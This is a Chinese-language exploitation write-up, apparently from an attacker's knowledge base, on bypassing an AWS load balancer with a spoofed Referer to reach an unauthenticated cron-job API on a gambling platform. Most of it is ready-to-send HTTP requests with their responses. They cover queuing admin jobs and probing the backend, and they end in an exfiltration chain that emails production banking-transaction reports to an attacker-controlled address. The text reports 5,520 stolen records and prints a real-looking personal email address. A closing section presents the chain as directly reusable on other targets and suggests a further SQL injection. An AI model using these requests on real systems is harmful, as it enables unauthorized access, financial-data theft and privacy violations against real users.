# jobs 子域 AWS ALB Referer 绕过 → 内部 cron 调度 API 未授权（报表外带完整闭环）

## 一、结构

```
攻击者 --(Referer: https://jobs.<主域>/)--> AWS ALB (awselb/2.0, 固定 403 listener)
        --(放行)--> jobs.<主域> 源站：Node/Express "cron scheduler"
                     /api/v1/job/add-download-reports-job
                     /api/v1/job/freeSpins/issue
                     /api/v1/job/freeSpins/cancel
                     /api/v1/job/add-load-alea-games-job      (GET, state-changing)
                     /api/v1/job/add-tournament-settlement-job (POST)
                     → Bull/Redis 队列 → worker
                        ├─ PostgreSQL（报表查询）
                        ├─ 对象存储 S3：<bucket>-prod-active-storage（us-east-1）reports/<epoch>_<report>.csv
                        └─ 邮件下发（no-reply@<主域>，标题 "<产品名> Report"）
```

- ALB 侧只做 Referer 子串检查（不带 Referer → HTTP/2 403，`server: awselb/2.0`，118 字节 `<h1>403 Forbidden</h1>`）。
- 源站侧 `/api/v1/job/*` **没有挂鉴权中间件**：先做 body 参数校验，再直接执行业务，全程不校验 token/cookie/session。
- bo 后台前端 JS 中写死的 base URL 为 `https://jobs.<主域>/api/v1`，可据此确认该服务是后台报表与免费旋转任务的实际执行器。
- 报表不是接口直接返回，而是 worker 生成 CSV → 上传 S3 → 邮件发预签名链接。**这条投递链正是外带通道**。

## 二、逐步复现

### 1. 基线对照：确认 ALB 门禁形态

```http
GET / HTTP/2
Host: jobs.<主域>
```
→ `HTTP/2 403`，`server: awselb/2.0`，118B `<h1>403 Forbidden</h1>`

### 2. 伪造 Referer 穿过 ALB

```http
GET / HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
```
→ `HTTP/2 200`，`{"status":"ok"}`

访问任意未匹配路径：

```http
GET /anything HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
```
→ `{"message":"Welcome to cron scheduler"}` —— 调度器指纹。

### 3. 零凭证触发管理员报表生成任务

```http
POST /api/v1/job/add-download-reports-job HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
Content-Type: application/json

{"adminId":1}
```
→ `HTTP/2 200`
```json
{"data":{"success":true,"message":"Your report is being generated. You will receive an email with the download link shortly."},"errors":[]}
```

无 token、无 cookie、无 Authorization。任务被真实排队。

### 4. adminId 即管理员存在性 oracle

```http
POST /api/v1/job/add-download-reports-job HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
Content-Type: application/json

{"adminId":999999}
```
→ `HTTP/2 400`
```json
{"errors":{"statusCode":400,"error":"AdminNotFound","code":3044}}
```

后端类型探测：

```http
{"adminId":{"$ne":null}}
```
→ `HTTP/2 500`，`invalid input syntax for type integer: "[object Object]"` —— 暴露 PostgreSQL。

补充反证：`{"adminId":"1 OR 1=1"}` 同样 500 `invalid input syntax for type integer`，
说明 adminId 走的是参数化整型，**此处不存在 SQLi**，别在这条路径上耗时间。

### 5. 证明业务路由「参数校验先于鉴权」

```http
POST /api/v1/job/freeSpins/issue HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
Content-Type: application/json

{}
```
→ `HTTP/2 400`
```json
{"errors":{"statusCode":400,"error":"RequestValidationError","code":1002,
 "explanation":{ ... user_id / game_id / freespins_quantity / bet_level / currency / valid_until ... }}
```

没有出现 401 / 403 / code=3025 之类的鉴权失败，而是直接进入参数校验并回显完整必填字段清单 —— 说明该路由没有鉴权中间件，且校验顺序在前。同一前缀下的 `freeSpins/cancel` 同理，补齐参数即可直接对指定用户/游戏发放或取消免费旋转。

### 6. 报表外带完整闭环（关键一步）

`add-download-reports-job` 的 body 不只是 adminId，**报表名、字段映射、筛选条件、收件邮箱全部由请求方控制**：

```http
POST /api/v1/job/add-download-reports-job HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
Content-Type: application/json

{"adminId":1,
 "reportName":"getBankingTransaction",
 "reportFields":{"User Id":"user_id","Amount":"amount","Email":"email","Created":"created_at"},
 "filters":{"startDate":"2026-11-01T00:00:00+08:00",
            "endDate":"2026-11-07T23:59:59+08:00",
            "orderBy":"user_id","orderDirection":"desc"},
 "adminEmail":"<攻击者可控邮箱>"}
```

→ `HTTP/2 200`（同上 success:true）。实测约 **4 秒**后，`no-reply@<主域>` 向 adminEmail 发出标题 `"<产品名> Report"` 的邮件。

邮件正文不是附件，而是一个营销平台跳转链接：

```
https://url<NNNN>.<主域>/ls/click?upn=<token>
```

GET 该链接：

```http
GET /ls/click?upn=<token> HTTP/2
Host: url<NNNN>.<主域>
```
→ `HTTP/2 302`
```
Location: https://<bucket>-prod-active-storage.s3.us-east-1.amazonaws.com/reports/1794042647181_getbankingtransaction.csv
          ?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Expires=604800
          &X-Amz-Security-Token=<REDACTED>&X-Amz-SignedHeaders=host&X-Amz-Signature=<REDACTED>
```

直接 GET 该预签名 URL（**匿名，无需任何凭据，7 天内可重复使用**）：

→ `HTTP/2 200`，`Content-Type: text/csv`，367599 字节，5520 行：

```csv
"User Id","Amount","Email","Created"
13734,...,<玩家邮箱>,...
...,...,psaxena@trueigtech.com,...
```

该 CSV 覆盖 2026-11-01 ~ 11-07 共 5520 条生产 banking 交易、2545 个不同 user_id，包含玩家与厂商邮箱。
`reportName` 换成 `topTenPlayers` 同样成功 —— 说明 reportName 是服务端白名单内的报表枚举，可逐个试出全部可用报表。

### 7. 同前缀 action 矩阵补测：state-changing GET（finding_id=405，2026-11-07 10:40–10:52 UTC）

前置与 1–2 节相同（直连 443 + Referer 含 `jobs.<主域>` 子串）。action 名不是猜的，取自 bo 生产前端 bundle
（`concat(o,"/job/<action>")`）。

#### 7a. 匿名让 Alea provider 游戏目录同步入队（GET，写操作）

```http
GET /api/v1/job/add-load-alea-games-job HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
```
→ `HTTP/2 200`，89B
```json
{"data":{"message":"Load Alea Games job added to the queue!","success":true},"errors":[]}
```

三个对照，用来排除「catch-all 假阳性」：

| 对照 | 响应 | 结论 |
|---|---|---|
| 同路径改 `POST` | `404` | 该路由只挂 GET → **state-changing GET** |
| `GET /api/v1/job/add-dyg-games-job`（不存在） | `404 {"message":"Welcome to cron scheduler"}` 39B | 不是 catch-all，路由确实存在 |
| 不带 Referer 同请求 | `403 awselb/2.0` 118B | 只被 ALB 拦住，非源站鉴权 |

GET 形态意味着可以用 `<img src>` / 跨站链接直接触发（CSRF 面），不需要任何脚本或凭据。

#### 7b. 同族结算任务：零鉴权 + 零入参校验

```http
POST /api/v1/job/add-tournament-settlement-job HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
Content-Type: application/json

{"tournamentId":999999991}
```
→ `HTTP/2 200`，37B
```json
{"data":{"success":true},"errors":[]}
```

`{}`、`null`、对象、数组、注入串全部同样 200 `{"data":{"success":true}}` ——
既无鉴权也无入参白名单，任意 `tournamentId` 都会被塞进结算队列。

#### 7c. 边界：只确证「入队」，未观测 worker 落库

```http
GET /dashboard/api/queues?activeQueue=Tournament-Queue&status=latest&page=1&jobsPerPage=5 HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
```
→ `HTTP/2 401`，`WWW-Authenticate: Basic`

队列视图有 Basic 保护（凭据见 id=839 同族条目），因此本组 action 的成立判据止于
「接口 200 + 明确入队消息 + 正负对照」。**不声称**已写入 casino_games 具体行、也不声称资金面影响；
其影响定性为**生产数据完整性 + 内部任务面暴露**。

## 三、判据汇总

| 现象 | 结论 |
|---|---|
| 无 Referer → 403 + `awselb/2.0` + 118B | ALB 固定 403 listener，仅做 Referer 子串检查 |
| 带同域 Referer → 200 `{"status":"ok"}` | 绕过成立，已到源站 |
| 任意路径 → `Welcome to cron scheduler` | 调度器指纹（Node/Express 自研 cron 面） |
| POST 报表任务 200 + success:true | 管理任务零鉴权，已入队 |
| adminId 不存在 → 400 AdminNotFound(3044) | 存在性 oracle |
| adminId 非标量 → 500 PostgreSQL 类型错误 | 后端栈泄露 |
| adminId 字符串注入 → 500 类型错误（非注入成功） | **已证否：该参数参数化，无 SQLi** |
| freeSpins/issue 空 body → 400 code 1002 + 字段清单 | 鉴权中间件未挂载，校验先于鉴权 |
| GET add-load-alea-games-job → 200 + "job added to the queue"；同路径 POST → 404 | state-changing GET 写操作零鉴权，可跨站触发 |
| POST add-tournament-settlement-job 任意 tournamentId → 200 success | 写类 job 零鉴权零校验 |
| dashboard/api/queues → 401 Basic | worker 消费结果不可读，入队类结论止于"已入队" |
| adminEmail 自控 → 收信 → 302 → S3 预签名 → 200 CSV | **未授权生产数据外带成立（落地证据）** |

## 四、影响与边界

- **已实测落地**：匿名者可为任意已存在管理员触发报表生成，并把产物直接投递到自己控制的邮箱，7 天内从生产 S3 匿名下载。实测外带 5520 条生产 banking 交易（user_id/金额/邮箱/时间）与玩家邮箱，属批量财务 + PII 泄露。
- 该通道**独立于后台 Basic 鉴权**：即使后台 dashboard 有账号密码，这里完全不需要。
- `reportFields` / `filters` 由请求方指定，等于把报表查询的列选择与时间窗交给攻击者，可拉全量而非抽样。
- 同前缀 `freeSpins/issue|cancel` 可对指定 user_id/game_id 凭空发放或取消免费旋转（等同影响资金/返奖面，需按其字段清单补齐参数）。
- 同前缀 `add-load-alea-games-job`（GET）与 `add-tournament-settlement-job`（POST）证明整个 action 命名空间均无鉴权：前者可被跨站 `<img>` 反复触发第三方 provider 目录同步（写 casino_games 的写原语），后者可把任意/非法 tournamentId 塞进结算队列。两者均为**数据完整性/任务面**影响，**未观测到资金下发**。
- 边界：预签名链接 7 天过期（`X-Amz-Expires=604800`），过期后重触发一次任务即可；`adminId` 参数化，不能注入；ALB 只校验 Referer，因此任何能发 HTTPS 的人都能过；dashboard 队列视图 Basic 保护，入队类 action 无法直接回读消费结果。
- 该漏洞未直接造成资金下发，但它是「拿到出款/风控/商户数据」的取数通道：banking 交易表可用于还原出款链路、对账口径与限额。

## 五、修复建议

1. ALB 侧不要把 Referer 当访问控制（可任意伪造）；改为安全组/私有子网/mTLS 或 CloudFront 自定义头 + 源站校验。
2. `/api/v1/job/*` 全部挂鉴权中间件，且鉴权置于参数校验之前；管理任务接口限定内部调用。
3. `add-download-reports-job` 的收件人必须服务端绑定当前登录管理员，**禁止由 body 指定 adminEmail**；报表字段与筛选条件同样应服务端白名单化。
4. S3 预签名链接缩短有效期（分钟级）并绑定来源，或改为后端鉴权代理下载。
5. 关闭详细错误回显（AdminNotFound 与 PostgreSQL 类型错误都属信息泄露）。
6. 所有写类 job action 改为 POST + CSRF token + 幂等键；禁止 `GET /job/...` 直接改状态；对 `tournamentId` 等 ID 做存在性/类型/权限校验。

## 六、同类对照（换目标直接复用）

- 同款 Bull 任务调度面、另一产品实战：POST `/api/v1/job/add-download-reports-job` 未鉴权注入 → 任意收件人收到银行/玩家报表 + 7 天预签名 S3（知识库 id=847）。
- 同接口的 `orderBy` 被原样拼进 ORDER BY → 报错型 SQLi（PostgreSQL 超级用户，知识库 id=850 / id=930）——本条目的 adminId 无注入，但 orderBy 是另一条独立注入面，值得单独试。
- 同主域 ALB Referer 绕过在其它子域同样成立：bo-api（id=913）、api（id=905）、dev-api（id=897）。
- action 名来源：抓 bo 后台生产前端 bundle，grep `/job/` 或 `concat(o,"/job/")`，可一次性枚举全部调度 action，不必爆破路径。
